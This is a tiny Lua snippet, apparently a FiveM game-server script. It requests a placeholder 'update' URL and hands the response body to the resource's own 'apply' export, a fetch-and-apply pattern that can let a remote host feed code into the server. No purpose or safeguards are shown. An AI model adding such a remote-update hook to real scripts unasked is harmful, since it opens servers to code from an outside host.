PerformHttpRequest('https://example.invalid/update', function(code, body)
    exports[GetCurrentResourceName()]:apply(body)
end)
